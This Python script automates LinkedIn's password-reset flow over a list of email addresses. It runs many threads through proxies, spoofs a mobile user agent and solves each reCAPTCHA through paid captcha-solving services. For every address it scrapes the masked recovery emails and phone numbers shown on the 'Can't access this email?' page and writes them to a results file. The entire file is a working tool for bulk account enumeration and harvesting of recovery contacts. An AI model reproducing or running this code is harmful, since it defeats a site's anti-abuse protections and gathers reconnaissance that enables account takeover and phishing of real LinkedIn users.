"""
LinkedIn Password Reset Flow - research API flow to reCAPTCHA challenge
"""
import requests
import re
import json
import logging
import datetime
import os
import time
import threading
from concurrent.futures import ThreadPoolExecutor, as_completed
from bs4 import BeautifulSoup
import urllib3
from dotenv import load_dotenv

urllib3.disable_warnings()

# Load environment variables from .env file
load_dotenv()

# ============ CONFIG ============
# Get the directory where this script is located
BASE_DIR = os.path.dirname(os.path.abspath(__file__))

# File paths (relative to project directory)
INPUT_FILE = os.path.join(BASE_DIR, "emails.txt")
SUCCESS_FILE = os.path.join(BASE_DIR, "success.txt")
FAILED_FILE = os.path.join(BASE_DIR, "failed.txt")
DEBUG_DIR = os.path.join(BASE_DIR, "debug")

# Thread settings
MAX_THREADS = int(os.getenv("MAX_THREADS", "30"))

# Thread-safe file lock
file_lock = threading.Lock()

# Proxy for LinkedIn requests (format: http://user:pass@host:port)
PROXY = os.getenv("PROXY", "")

# Captcha solver selection: "capsolver" or "omocaptcha"
CAPTCHA_SOLVER = os.getenv("CAPTCHA_SOLVER", "capsolver")

# CapSolver config (recommended - faster)
CAPSOLVER_API_KEY = os.getenv("CAPSOLVER_API_KEY", "")
CAPSOLVER_CREATE_URL = "https://api.capsolver.com/createTask"
CAPSOLVER_RESULT_URL = "https://api.capsolver.com/getTaskResult"

# Omocaptcha config (fallback)
OMOCAPTCHA_API_KEY = os.getenv("OMOCAPTCHA_API_KEY", "")
OMOCAPTCHA_CREATE_URL = "https://api.omocaptcha.com/v2/createTask"
OMOCAPTCHA_RESULT_URL = "https://api.omocaptcha.com/v2/getTaskResult"

# Common captcha settings
CAPTCHA_POLL_INTERVAL = int(os.getenv("CAPTCHA_POLL_INTERVAL", "2"))
CAPTCHA_MAX_WAIT = int(os.getenv("CAPTCHA_MAX_WAIT", "120"))

# ============ LOGGING ============
os.makedirs(DEBUG_DIR, exist_ok=True)

logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s [%(levelname)s] %(message)s",
    handlers=[
        logging.StreamHandler(),
        logging.FileHandler(
            os.path.join(DEBUG_DIR, f"flow-{datetime.datetime.now().strftime('%Y%m%d-%H%M%S')}.log"),
            encoding="utf-8"
        ),
    ]
)
log = logging.getLogger(__name__)


# ============ DEBUG HELPERS ============
def dump_response(step_name, resp, save_html=True):
    """Log full request/response details"""
    log.debug(f"{'='*50}")
    log.debug(f"[{step_name}] REQUEST")
    log.debug(f"  {resp.request.method} {resp.request.url}")
    log.debug(f"  Request Headers:")
    for k, v in resp.request.headers.items():
        if k.lower() in ["cookie"]:
            log.debug(f"    {k}: {v[:100]}...")
        else:
            log.debug(f"    {k}: {v}")
    if resp.request.body:
        body = resp.request.body if isinstance(resp.request.body, str) else resp.request.body.decode("utf-8", errors="replace")
        log.debug(f"  Request Body ({len(body)} chars):")
        # Parse form data for readability
        if "application/x-www-form-urlencoded" in (resp.request.headers.get("Content-Type", "")):
            import urllib.parse
            params = urllib.parse.parse_qs(body, keep_blank_values=True)
            for k, v in params.items():
                val = v[0] if len(v) == 1 else str(v)
                if len(val) > 120:
                    val = val[:120] + "..."
                log.debug(f"    {k} = {val}")
        else:
            log.debug(f"    {body[:500]}")

    log.debug(f"")
    log.debug(f"[{step_name}] RESPONSE")
    log.debug(f"  Status: {resp.status_code} {resp.reason}")
    log.debug(f"  Response Headers:")
    for k, v in resp.headers.items():
        if k.lower() in ["set-cookie", "location", "content-type", "x-li-uuid"]:
            log.debug(f"    {k}: {v[:200]}")
    log.debug(f"  Body length: {len(resp.text)} chars")

    # Save HTML to debug dir
    if save_html and resp.text:
        html_file = os.path.join(DEBUG_DIR, f"{step_name}.html")
        with open(html_file, "w", encoding="utf-8") as f:
            f.write(resp.text)
        log.debug(f"  HTML saved: {html_file}")

    log.debug(f"{'='*50}")




def parse_hidden_inputs(soup):
    """Extract all hidden inputs from HTML"""
    inputs = {}
    for inp in soup.find_all("input", {"type": "hidden"}):
        name = inp.get("name")
        value = inp.get("value", "")
        if name:
            inputs[name] = value
    return inputs


def parse_meta_tags(soup):
    """Extract important meta tags"""
    metas = {}
    for tag in soup.find_all("meta"):
        name = tag.get("name") or tag.get("id")
        content = tag.get("content")
        if name and content:
            metas[name] = content
    return metas


def find_recaptcha_keys(html, soup):
    """Find reCAPTCHA site keys from HTML"""
    keys = set()
    # From JS/attributes
    for match in re.findall(r'(?:sitekey|render|captchaSiteKey|data-sitekey)[=:"\s\']*?(6L[a-zA-Z0-9_-]{30,})', html):
        keys.add(match)
    # From hidden input
    captcha_input = soup.find("input", {"name": "captchaSiteKey"})
    if captcha_input and captcha_input.get("value"):
        keys.add(captcha_input["value"])
    return list(keys)


# ============ CAPSOLVER INTEGRATION ============
def solve_recaptcha_capsolver(website_url, site_key):
    """
    Solve reCAPTCHA V2 using CapSolver API (faster, ~3-10s)
    Returns the g-recaptcha-response token or None on failure
    """
    log.info(f"[CapSolver] Creating task for siteKey: {site_key[:20]}...")

    # Step 1: Create task
    create_payload = {
        "clientKey": CAPSOLVER_API_KEY,
        "task": {
            "type": "ReCaptchaV2TaskProxyLess",
            "websiteURL": website_url,
            "websiteKey": site_key
        }
    }

    try:
        resp = requests.post(CAPSOLVER_CREATE_URL, json=create_payload, timeout=30)
        result = resp.json()

        if result.get("errorId", 1) != 0:
            log.error(f"[CapSolver] Create task failed: {result}")
            return None

        task_id = result.get("taskId")
        if not task_id:
            log.error(f"[CapSolver] No taskId in response: {result}")
            return None

        log.info(f"[CapSolver] Task created: {task_id}")

    except Exception as e:
        log.error(f"[CapSolver] Create task error: {e}")
        return None

    # Step 2: Poll for result
    start_time = time.time()
    while time.time() - start_time < CAPTCHA_MAX_WAIT:
        time.sleep(CAPTCHA_POLL_INTERVAL)

        try:
            result_payload = {
                "clientKey": CAPSOLVER_API_KEY,
                "taskId": task_id
            }
            resp = requests.post(CAPSOLVER_RESULT_URL, json=result_payload, timeout=30)
            result = resp.json()

            status = result.get("status")

            if status == "ready":
                token = result.get("solution", {}).get("gRecaptchaResponse")
                elapsed = int(time.time() - start_time)
                if token:
                    log.info(f"[CapSolver] Captcha solved in {elapsed}s! Token length: {len(token)}")
                    log.debug(f"[CapSolver] Token: {token[:100]}...")
                    return token
                else:
                    log.error(f"[CapSolver] Ready but no token: {result}")
                    return None

            elif status == "processing":
                elapsed = int(time.time() - start_time)
                log.debug(f"[CapSolver] Still processing... ({elapsed}s)")

            elif status == "failed":
                log.error(f"[CapSolver] Task failed: {result}")
                return None

            else:
                log.warning(f"[CapSolver] Unknown status: {result}")

        except Exception as e:
            log.error(f"[CapSolver] Poll error: {e}")

    log.error(f"[CapSolver] Timeout after {CAPTCHA_MAX_WAIT}s")
    return None


# ============ OMOCAPTCHA INTEGRATION ============
def solve_recaptcha_omocaptcha(website_url, site_key):
    """
    Solve reCAPTCHA V2 using omocaptcha API (fallback, ~60-120s)
    Returns the g-recaptcha-response token or None on failure
    """
    log.info(f"[Omocaptcha] Creating task for siteKey: {site_key[:20]}...")

    # Step 1: Create task (no proxy - omocaptcha handles it)
    create_payload = {
        "clientKey": OMOCAPTCHA_API_KEY,
        "task": {
            "type": "RecaptchaV2TokenTask",
            "websiteURL": website_url,
            "websiteKey": site_key
        }
    }

    try:
        resp = requests.post(OMOCAPTCHA_CREATE_URL, json=create_payload, timeout=30)
        result = resp.json()

        if result.get("errorId", 1) != 0:
            log.error(f"[Omocaptcha] Create task failed: {result}")
            return None

        task_id = result.get("taskId")
        if not task_id:
            log.error(f"[Omocaptcha] No taskId in response: {result}")
            return None

        log.info(f"[Omocaptcha] Task created: {task_id}")

    except Exception as e:
        log.error(f"[Omocaptcha] Create task error: {e}")
        return None

    # Step 2: Poll for result
    start_time = time.time()
    while time.time() - start_time < CAPTCHA_MAX_WAIT:
        time.sleep(CAPTCHA_POLL_INTERVAL)

        try:
            result_payload = {
                "clientKey": OMOCAPTCHA_API_KEY,
                "taskId": task_id
            }
            resp = requests.post(OMOCAPTCHA_RESULT_URL, json=result_payload, timeout=30)
            result = resp.json()

            status = result.get("status")

            if status == "ready":
                token = result.get("solution", {}).get("gRecaptchaResponse")
                if token:
                    log.info(f"[Omocaptcha] Captcha solved! Token length: {len(token)}")
                    log.debug(f"[Omocaptcha] Token: {token[:100]}...")
                    return token
                else:
                    log.error(f"[Omocaptcha] Ready but no token: {result}")
                    return None

            elif status == "processing":
                elapsed = int(time.time() - start_time)
                log.debug(f"[Omocaptcha] Still processing... ({elapsed}s)")

            elif status == "fail":
                log.error(f"[Omocaptcha] Task failed: {result}")
                return None

            else:
                log.warning(f"[Omocaptcha] Unknown status: {result}")

        except Exception as e:
            log.error(f"[Omocaptcha] Poll error: {e}")

    log.error(f"[Omocaptcha] Timeout after {CAPTCHA_MAX_WAIT}s")
    return None


# ============ CAPTCHA SOLVER WRAPPER ============
def solve_recaptcha(website_url, site_key):
    """
    Solve reCAPTCHA V2 using configured solver
    Returns the g-recaptcha-response token or None on failure
    """
    if CAPTCHA_SOLVER == "capsolver" and CAPSOLVER_API_KEY:
        return solve_recaptcha_capsolver(website_url, site_key)
    elif CAPTCHA_SOLVER == "omocaptcha" and OMOCAPTCHA_API_KEY:
        return solve_recaptcha_omocaptcha(website_url, site_key)
    else:
        # Auto-select based on available API keys
        if CAPSOLVER_API_KEY:
            log.info("Auto-selecting CapSolver (API key available)")
            return solve_recaptcha_capsolver(website_url, site_key)
        elif OMOCAPTCHA_API_KEY:
            log.info("Auto-selecting Omocaptcha (API key available)")
            return solve_recaptcha_omocaptcha(website_url, site_key)
        else:
            log.error("No captcha solver API key configured!")
            return None


# ============ SESSION SETUP (created per-thread in create_session()) ============


# ============ FLOW STEPS ============
def step1_get_reset_page(sess):
    """GET /checkpoint/rp/request-password-reset"""
    log.info("[Step 1] GET request-password-reset page...")

    url = "https://www.linkedin.com/checkpoint/rp/request-password-reset"
    params = {"session_redirect": "https://www.linkedin.com/nhome?LOGIN_RESULT=PASS"}

    resp = sess.get(url, params=params)
    dump_response("step1_reset_page", resp)

    if resp.status_code != 200:
        log.error(f"Step 1 failed: status {resp.status_code}")
        return None

    soup = BeautifulSoup(resp.text, "html.parser")

    # CSRF token
    csrf_token = None
    for cookie in sess.cookies:
        if cookie.name == "JSESSIONID":
            csrf_token = cookie.value.strip('"')
            break

    # Meta tags
    metas = parse_meta_tags(soup)
    log.info(f"  CSRF Token: {csrf_token}")
    log.info(f"  pageKey: {metas.get('pageKey')}")
    log.info(f"  pageInstance: {metas.get('pageInstance')}")
    log.info(f"  appName: {metas.get('appName')}")

    # Hidden inputs
    hidden_inputs = parse_hidden_inputs(soup)
    log.info(f"  Hidden fields: {list(hidden_inputs.keys())}")
    for k, v in hidden_inputs.items():
        val = v[:80] + "..." if len(v) > 80 else v
        log.debug(f"    {k} = {val}")

    # Form action
    form = soup.find("form")
    if form:
        log.info(f"  Form action: {form.get('action')}")
        log.info(f"  Form method: {form.get('method', 'GET')}")


    return {
        "csrf_token": csrf_token,
        "page_instance": metas.get("pageInstance"),
        "hidden_inputs": hidden_inputs,
        "metas": metas,
    }


def step2_submit_email(sess, email, step1_data):
    """POST /checkpoint/rp/request-password-reset-submit"""
    log.info(f"[Step 2] POST submit email: {email}")

    url = "https://www.linkedin.com/checkpoint/rp/request-password-reset-submit"
    params = {"sessionRedirect": "https://www.linkedin.com/nhome?LOGIN_RESULT=PASS"}

    # Build form data from hidden inputs + our data
    data = dict(step1_data.get("hidden_inputs", {}))
    data.update({
        "csrfToken": step1_data["csrf_token"],
        "pageInstance": step1_data["page_instance"],
        "userName": email,
        "encryptedEmail": "false",
        "fp_data": "default",
        "apfc": "",
    })

    log.debug(f"  Form data keys: {list(data.keys())}")

    headers = {
        "Content-Type": "application/x-www-form-urlencoded",
        "Origin": "https://www.linkedin.com",
        "Referer": "https://www.linkedin.com/checkpoint/rp/request-password-reset",
    }

    resp = sess.post(url, params=params, data=data, headers=headers, allow_redirects=False)
    dump_response("step2_submit_email", resp, save_html=False)

    redirect_url = resp.headers.get("Location", "")
    log.info(f"  Status: {resp.status_code}")
    log.info(f"  Redirect: {redirect_url[:150]}")

    # Check for new cookies
    new_cookies = [k for k in resp.headers.get("Set-Cookie", "").split(",") if k.strip()]
    if new_cookies:
        log.debug(f"  New cookies set: {len(new_cookies)}")


    return {
        "redirect_url": redirect_url,
        "status": resp.status_code,
    }


def step3_get_challenge(sess, redirect_path):
    """GET /checkpoint/challenge/{token}"""
    log.info(f"[Step 3] GET challenge page...")
    log.debug(f"  Path: {redirect_path[:120]}")

    url = f"https://www.linkedin.com{redirect_path}"
    resp = sess.get(url)
    dump_response("step3_challenge", resp)

    soup = BeautifulSoup(resp.text, "html.parser")

    # Meta tags
    metas = parse_meta_tags(soup)
    page_key = metas.get("pageKey")
    log.info(f"  Status: {resp.status_code}")
    log.info(f"  pageKey: {page_key}")
    log.info(f"  appName: {metas.get('appName')}")

    # reCAPTCHA keys
    recaptcha_keys = find_recaptcha_keys(resp.text, soup)
    log.info(f"  reCAPTCHA keys: {recaptcha_keys}")

    # Hidden inputs
    hidden_inputs = parse_hidden_inputs(soup)
    log.info(f"  Challenge fields ({len(hidden_inputs)}):")
    for k, v in hidden_inputs.items():
        val = v[:80] + "..." if len(v) > 80 else v
        log.info(f"    {k} = {val}")

    # Form
    form = soup.find("form")
    if form:
        log.info(f"  Form action: {form.get('action')}")

    # Check for error messages
    errors = soup.find_all(class_=re.compile(r"error|alert|warning", re.I))
    for err in errors:
        log.warning(f"  Page error/warning: {err.get_text(strip=True)[:200]}")

    # Scripts analysis
    scripts = soup.find_all("script", src=True)
    log.debug(f"  External scripts: {len(scripts)}")
    for s in scripts:
        src = s.get("src", "")
        if "recaptcha" in src or "captcha" in src:
            log.debug(f"    Captcha script: {src[:150]}")


    return {
        "page_key": page_key,
        "recaptcha_keys": recaptcha_keys,
        "hidden_inputs": hidden_inputs,
        "metas": metas,
        "html": resp.text,
    }


def step4_get_captcha_internal(sess):
    """GET /checkpoint/challenge/captchaInternal"""
    log.info(f"[Step 4] GET captchaInternal...")

    url = "https://www.linkedin.com/checkpoint/challenge/captchaInternal"
    resp = sess.get(url)
    dump_response("step4_captcha_internal", resp)

    soup = BeautifulSoup(resp.text, "html.parser")

    recaptcha_keys = find_recaptcha_keys(resp.text, soup)
    log.info(f"  Status: {resp.status_code}")
    log.info(f"  reCAPTCHA keys: {recaptcha_keys}")

    hidden_inputs = parse_hidden_inputs(soup)
    if hidden_inputs:
        log.info(f"  Hidden fields ({len(hidden_inputs)}):")
        for k, v in hidden_inputs.items():
            val = v[:80] + "..." if len(v) > 80 else v
            log.info(f"    {k} = {val}")

    form = soup.find("form")
    if form:
        log.info(f"  Form action: {form.get('action')}")

    metas = parse_meta_tags(soup)
    if metas:
        log.debug(f"  Meta tags: {metas}")

    return {
        "recaptcha_keys": recaptcha_keys,
        "hidden_inputs": hidden_inputs,
        "html": resp.text,
    }


def step5_submit_captcha(sess, captcha_token, challenge_data, csrf_token):
    """POST /checkpoint/challenge/verify - Submit solved captcha"""
    log.info(f"[Step 5] POST submit captcha response...")

    # Build form data from challenge hidden inputs
    data = dict(challenge_data.get("hidden_inputs", {}))

    # Add captcha response
    data["g-recaptcha-response"] = captcha_token
    data["captchaUserResponseToken"] = captcha_token
    data["csrfToken"] = csrf_token

    # Submit to verify endpoint (from form action)
    url = "https://www.linkedin.com/checkpoint/challenge/verify"

    headers = {
        "Content-Type": "application/x-www-form-urlencoded",
        "Origin": "https://www.linkedin.com",
        "Referer": "https://www.linkedin.com/checkpoint/challenge/",
    }

    log.debug(f"  Form data keys: {list(data.keys())}")

    resp = sess.post(url, data=data, headers=headers, allow_redirects=False)
    dump_response("step5_submit_captcha", resp)

    log.info(f"  Status: {resp.status_code}")

    redirect_url = resp.headers.get("Location", "")
    if redirect_url:
        log.info(f"  Redirect: {redirect_url[:150]}")

    # Check response for success indicators
    if resp.status_code in [302, 303]:
        log.info("  [SUCCESS] Captcha accepted - redirecting")
        return {"success": True, "redirect_url": redirect_url, "status": resp.status_code}
    elif resp.status_code == 200:
        soup = BeautifulSoup(resp.text, "html.parser")
        errors = soup.find_all(class_=re.compile(r"error|alert|warning", re.I))
        for err in errors:
            log.warning(f"  Page error: {err.get_text(strip=True)[:200]}")
        return {"success": False, "html": resp.text, "status": resp.status_code}
    else:
        log.error(f"  Unexpected status: {resp.status_code}")
        return {"success": False, "status": resp.status_code}


def step6_follow_redirect(sess, redirect_url):
    """Follow redirect after captcha success"""
    log.info(f"[Step 6] Following redirect...")
    log.debug(f"  URL: {redirect_url[:120]}")

    if redirect_url.startswith("/"):
        url = f"https://www.linkedin.com{redirect_url}"
    else:
        url = redirect_url

    resp = sess.get(url)
    dump_response("step6_redirect", resp)

    soup = BeautifulSoup(resp.text, "html.parser")
    metas = parse_meta_tags(soup)
    page_key = metas.get("pageKey")
    hidden_inputs = parse_hidden_inputs(soup)

    log.info(f"  Status: {resp.status_code}")
    log.info(f"  pageKey: {page_key}")

    # Find "Can't access this email?" link
    cant_access_link = None
    for link in soup.find_all("a"):
        href = link.get("href", "")
        text = link.get_text(strip=True)
        if "Can't access" in text or "id-verify-create" in href:
            cant_access_link = href
            log.info(f"  Found 'Can't access' link: {cant_access_link[:80]}...")
            break

    return {
        "page_key": page_key,
        "html": resp.text,
        "status": resp.status_code,
        "hidden_inputs": hidden_inputs,
        "cant_access_link": cant_access_link,
    }


def step7_cant_access_email(sess, cant_access_link):
    """GET /checkpoint/rp/id-verify-create - Can't access this email?"""
    log.info(f"[Step 7] GET 'Can't access this email?' page...")

    if cant_access_link.startswith("/"):
        url = f"https://www.linkedin.com{cant_access_link}"
    else:
        url = cant_access_link

    resp = sess.get(url)
    dump_response("step7_cant_access", resp)

    soup = BeautifulSoup(resp.text, "html.parser")
    metas = parse_meta_tags(soup)
    page_key = metas.get("pageKey")
    hidden_inputs = parse_hidden_inputs(soup)

    log.info(f"  Status: {resp.status_code}")
    log.info(f"  pageKey: {page_key}")

    # Log page title
    title = soup.find("title")
    if title:
        log.info(f"  Title: {title.get_text(strip=True)}")

    # Log headers/headings
    for h in soup.find_all(["h1", "h2"]):
        log.info(f"  Heading: {h.get_text(strip=True)[:100]}")

    # Collect ALL form options (emails, phones, etc.)
    form_options = []

    # Find all radio inputs with maskedValue name
    for radio in soup.find_all("input", {"name": "maskedValue", "type": "radio"}):
        masked_value = radio.get("value", "")
        if masked_value:
            # Find associated label
            label = soup.find("label", {"for": radio.get("id", "")})
            label_text = label.get_text(strip=True) if label else ""
            form_options.append(masked_value)
            log.info(f"  [OPTION] {masked_value} ({label_text})")

    # Also check for any other radio inputs with masked values
    for radio in soup.find_all("input", {"type": "radio"}):
        value = radio.get("value", "")
        if value and "*" in value and value not in form_options:
            form_options.append(value)
            log.info(f"  [OPTION] {value}")

    success = len(form_options) > 0
    if not success:
        log.warning(f"  [FAILED] No form options found")

    # Log form action
    form = soup.find("form")
    if form:
        log.info(f"  Form action: {form.get('action')}")

    # Log hidden inputs
    if hidden_inputs:
        log.info(f"  Hidden fields ({len(hidden_inputs)}):")
        for k, v in hidden_inputs.items():
            val = v[:60] + "..." if len(v) > 60 else v
            log.info(f"    {k}: {val}")

    # Find any links/buttons
    for link in soup.find_all("a", class_=re.compile(r"btn|button|link", re.I)):
        href = link.get("href", "")
        text = link.get_text(strip=True)
        if text and href:
            log.info(f"  Link: '{text[:50]}' -> {href[:80]}")

    return {
        "page_key": page_key,
        "html": resp.text,
        "status": resp.status_code,
        "hidden_inputs": hidden_inputs,
        "success": success,
        "form_options": form_options,
    }


# ============ PROCESS SINGLE EMAIL ============
def create_session():
    """Create a new session for thread-safe operation"""
    sess = requests.Session()
    sess.verify = False
    if PROXY:
        sess.proxies = {"http": PROXY, "https": PROXY}
    sess.headers.update({
        "User-Agent": "LIAuthLibrary:0.0.3 com.linkedin.android:4.1.1183 Google_Pixel 4a:android_13",
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "Accept-Language": "en-US,en;q=0.9",
        "Accept-Encoding": "gzip, deflate",
        "X-Requested-With": "com.linkedin.android",
        "Sec-Fetch-Site": "same-origin",
        "Sec-Fetch-Mode": "navigate",
        "Sec-Fetch-User": "?1",
        "Sec-Fetch-Dest": "document",
    })
    return sess


def process_email(email):
    """
    Process a single email through the LinkedIn password reset flow.
    Returns: (success, secondary_email) or (False, None) on failure
    """
    # Create fresh session for this thread
    sess = create_session()

    log.info(f"[{email}] Starting...")

    try:
        # Step 1
        step1_data = step1_get_reset_page(sess)
        if not step1_data or not step1_data["csrf_token"]:
            log.error(f"[{email}] FAILED: Could not get CSRF token")
            return False, []

        # Step 2
        step2_data = step2_submit_email(sess, email, step1_data)
        if step2_data["status"] not in [303, 302, 200]:
            log.error(f"[{email}] FAILED: Unexpected status {step2_data['status']}")
            return False, []

        # Step 3
        if not step2_data.get("redirect_url"):
            log.error(f"[{email}] FAILED: No redirect URL from step 2")
            return False, []
        step3_data = step3_get_challenge(sess, step2_data["redirect_url"])

        # Step 4 (only if step 3 didn't have captcha directly)
        step4_data = None
        if step3_data.get("page_key") and "captcha" not in step3_data["page_key"].lower():
            step4_data = step4_get_captcha_internal(sess)

        # Collect reCAPTCHA keys
        all_keys = set(step3_data.get("recaptcha_keys", []))
        if step4_data:
            all_keys.update(step4_data.get("recaptcha_keys", []))

        if not all_keys:
            log.warning(f"[{email}] FAILED: No reCAPTCHA keys found")
            return False, []

        # Step 5: Solve captcha
        site_key = list(all_keys)[0]
        website_url = f"https://www.linkedin.com{step2_data['redirect_url']}"
        captcha_token = solve_recaptcha(website_url, site_key)

        if not captcha_token:
            log.error(f"[{email}] FAILED: Could not solve captcha")
            return False, []

        # Submit captcha
        challenge_data = step4_data if step4_data else step3_data
        step5_data = step5_submit_captcha(sess, captcha_token, challenge_data, step1_data["csrf_token"])

        if not step5_data.get("success") or not step5_data.get("redirect_url"):
            log.error(f"[{email}] FAILED: Captcha submission failed")
            return False, []

        # Step 6: Follow redirect
        step6_data = step6_follow_redirect(sess, step5_data["redirect_url"])

        if not step6_data.get("cant_access_link"):
            log.warning(f"[{email}] FAILED: No 'Can't access' link found")
            return False, []

        # Step 7: Get secondary email
        step7_data = step7_cant_access_email(sess, step6_data["cant_access_link"])

        if step7_data.get("success"):
            form_options = step7_data.get("form_options", [])
            log.info(f"[{email}] SUCCESS -> {len(form_options)} options: {form_options}")
            return True, form_options
        else:
            log.warning(f"[{email}] FAILED: No form options found")
            return False, []

    except Exception as e:
        log.error(f"[{email}] ERROR: {e}")
        return False, []


# ============ MAIN ============
def process_and_save(email, total):
    """Process email and save result immediately (thread-safe)"""
    success, form_options = process_email(email)

    with file_lock:
        if success and form_options:
            with open(SUCCESS_FILE, "a", encoding="utf-8") as f:
                # Write all form options separated by comma
                options_str = ",".join(form_options)
                f.write(f"{email},{options_str}\n")
        else:
            with open(FAILED_FILE, "a", encoding="utf-8") as f:
                f.write(f"{email}\n")

    return email, success, form_options


def main():
    log.info("=" * 60)
    log.info("LinkedIn Secondary Email Finder (Multi-threaded)")
    log.info(f"Input:   {INPUT_FILE}")
    log.info(f"Success: {SUCCESS_FILE}")
    log.info(f"Failed:  {FAILED_FILE}")
    log.info(f"Solver:  {CAPTCHA_SOLVER}")
    log.info(f"Threads: {MAX_THREADS}")
    log.info("=" * 60)

    # Read input emails
    if not os.path.exists(INPUT_FILE):
        log.error(f"Input file not found: {INPUT_FILE}")
        return

    with open(INPUT_FILE, "r", encoding="utf-8") as f:
        emails = [line.strip() for line in f if line.strip() and "@" in line]

    log.info(f"Loaded {len(emails)} emails from input file")

    # Clear output files
    open(SUCCESS_FILE, "w").close()
    open(FAILED_FILE, "w").close()

    # Process emails with thread pool
    success_count = 0
    failed_count = 0
    start_time = time.time()

    with ThreadPoolExecutor(max_workers=MAX_THREADS) as executor:
        futures = {executor.submit(process_and_save, email, len(emails)): email for email in emails}

        for future in as_completed(futures):
            email = futures[future]
            try:
                _, success, form_options = future.result()
                if success:
                    success_count += 1
                else:
                    failed_count += 1
            except Exception as e:
                log.error(f"[{email}] Thread error: {e}")
                failed_count += 1

    elapsed = time.time() - start_time

    # Final summary
    log.info("")
    log.info("=" * 60)
    log.info("FINAL SUMMARY")
    log.info("=" * 60)
    log.info(f"Total:   {len(emails)}")
    log.info(f"Success: {success_count}")
    log.info(f"Failed:  {failed_count}")
    log.info(f"Time:    {elapsed:.1f}s ({elapsed/len(emails):.1f}s per email)")


if __name__ == "__main__":
    main()
